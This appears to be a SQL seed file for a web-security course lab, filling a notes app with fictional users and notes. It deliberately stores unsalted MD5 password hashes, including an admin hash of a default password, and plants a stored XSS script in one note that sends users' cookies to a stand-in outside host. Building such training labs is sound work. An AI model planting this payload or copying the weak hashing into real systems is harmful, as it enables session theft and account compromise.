-- Notes v1 sample data. Everything here is made up for the escbash course
-- "Web Application Security". Passwords are listed in LAB-CONTRACT.md.
PRAGMA foreign_keys = ON;

CREATE TABLE users (
  id            INTEGER PRIMARY KEY,
  username      TEXT NOT NULL UNIQUE,
  display_name  TEXT NOT NULL,
  role          TEXT NOT NULL CHECK (role IN ('user', 'admin')),
  password_hash TEXT NOT NULL
);

CREATE TABLE notes (
  id         INTEGER PRIMARY KEY,
  owner_id   INTEGER NOT NULL REFERENCES users(id),
  title      TEXT NOT NULL,
  body       TEXT NOT NULL,
  shared     INTEGER NOT NULL DEFAULT 0 CHECK (shared IN (0, 1)),
  created_at TEXT NOT NULL DEFAULT (strftime('%Y-%m-%d %H:%M:%S', 'now'))
);

-- MD5 hashes, no salt (this is one of the bugs).
INSERT INTO users (id, username, display_name, role, password_hash) VALUES
  (1, 'admin', 'Notes Admin',  'admin', '21232f297a57a5a743894a0e4a801fc3'),
  (2, 'alice', 'Alice Moreno', 'user',  '522d80bddc3fbfeb2fe9ecea673e4d26'),
  (3, 'bob',   'Bob Tanaka',   'user',  'ab019d9cbdee6806b4e4516d42233ba2'),
  (4, 'carol', 'Carol Okafor', 'user',  '6f89b6a4e082f69b6807fc30d281c1ce');

INSERT INTO notes (id, owner_id, title, body, shared, created_at) VALUES
  (1, 1, 'Q4 access review',
   'Accounts to remove before the audit: contractor-07, old-ci-bot.
Admin password still on the default. Change it after the release.', 0, '2026-12-01 09:12:00'),
  (2, 2, 'Deploy checklist for payments-api',
   '1. Check the error rate dashboard.
2. Deploy to staging and run the smoke tests.
3. Deploy to prod between 10:00 and 16:00, never on Friday.', 1, '2026-12-02 10:30:00'),
  (3, 2, 'My on-call notes',
   'Pager rotation starts Monday. Remember to test the VPN at home first.', 0, '2026-12-03 18:05:00'),
  (4, 3, 'Team lunch poll',
   'Pizza or noodles on Thursday? Reply in the thread.
<script>fetch(''http://198.51.100.23/c?cookie=''+document.cookie)</script>', 1, '2026-12-04 11:45:00'),
  (5, 3, 'Interview questions',
   'Questions for the SRE candidate on Tuesday. Do not share before the interview.', 0, '2026-12-05 08:20:00'),
  (6, 4, 'Staging database credentials',
   'host: db-staging.internal.example
user: notes_app
password: Winter-Staging-2026
Move this to the secrets manager.', 0, '2026-12-06 14:10:00'),
  (7, 4, 'Incident 2026-11-03 timeline',
   '10:02 alerts for payments-api 5xx
10:09 rollback started
10:21 error rate normal again', 1, '2026-12-07 16:40:00'),
  (8, 2, 'Ideas for the team offsite',
   'Hands-on session on log analysis. Board games in the evening.', 0, '2026-12-08 12:00:00');
